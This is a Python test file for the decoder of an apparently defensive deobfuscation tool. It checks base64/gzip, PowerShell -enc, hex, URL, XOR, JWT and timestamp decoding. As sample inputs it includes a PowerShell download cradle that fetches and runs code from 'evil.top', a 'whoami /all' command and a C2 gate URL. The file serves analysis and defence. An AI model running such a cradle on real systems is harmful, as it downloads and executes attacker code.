import base64
import gzip

from centinela import decoder


def test_magic_layers():
    payload = b"IEX (New-Object Net.WebClient).DownloadString('http://evil.top/a')"
    blob = base64.b64encode(gzip.compress(payload)).decode()
    steps = decoder.magic(blob)
    assert steps[-1][1] == payload.decode()


def test_powershell_enc():
    enc = base64.b64encode("whoami /all".encode("utf-16le")).decode()
    assert decoder.magic(f"powershell -enc {enc}")[-1][1] == "whoami /all"


def test_hex_url_html():
    assert decoder.magic("68747470733a2f2f6576696c2e746f702f78")[-1][1] == "https://evil.top/x"
    assert decoder.magic("%68%74%74%70%3A%2F%2Fevil.top")[-1][1] == "http://evil.top"
    assert decoder.run_recipe("&lt;script&gt;", ["Entidades HTML"]) == "<script>"


def test_recipe_and_xor():
    assert decoder.run_recipe("aGVsbG8=", ["Base64 → texto", "ROT13"]) == "uryyb"
    data = bytes(b ^ 0x41 for b in b"http://c2.evil.top/gate.php")
    key, _score, text = decoder.xor_bruteforce(data, top=1)[0]
    assert key == 0x41 and text == "http://c2.evil.top/gate.php"
    assert decoder.run_recipe(data.hex(), ["Hex → texto", "XOR con clave"], "0x41") == "http://c2.evil.top/gate.php"


def test_jwt_none():
    info = decoder.jwt_decode("eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsImV4cCI6MTcwMDAwMDAwMH0.")
    assert info["payload"]["sub"] == "admin"
    assert any("none" in n for n in info["notas"])


def test_timestamps():
    assert decoder.convert_timestamp("1700000000") == {"Unix (segundos)": "2023-11-14 22:13:20 UTC"}
    assert "Unix (milisegundos)" in decoder.convert_timestamp("1700000000000")
    assert decoder.convert_timestamp("133475904000000000") == {"Windows FILETIME": "2023-12-21 00:00:00 UTC"}
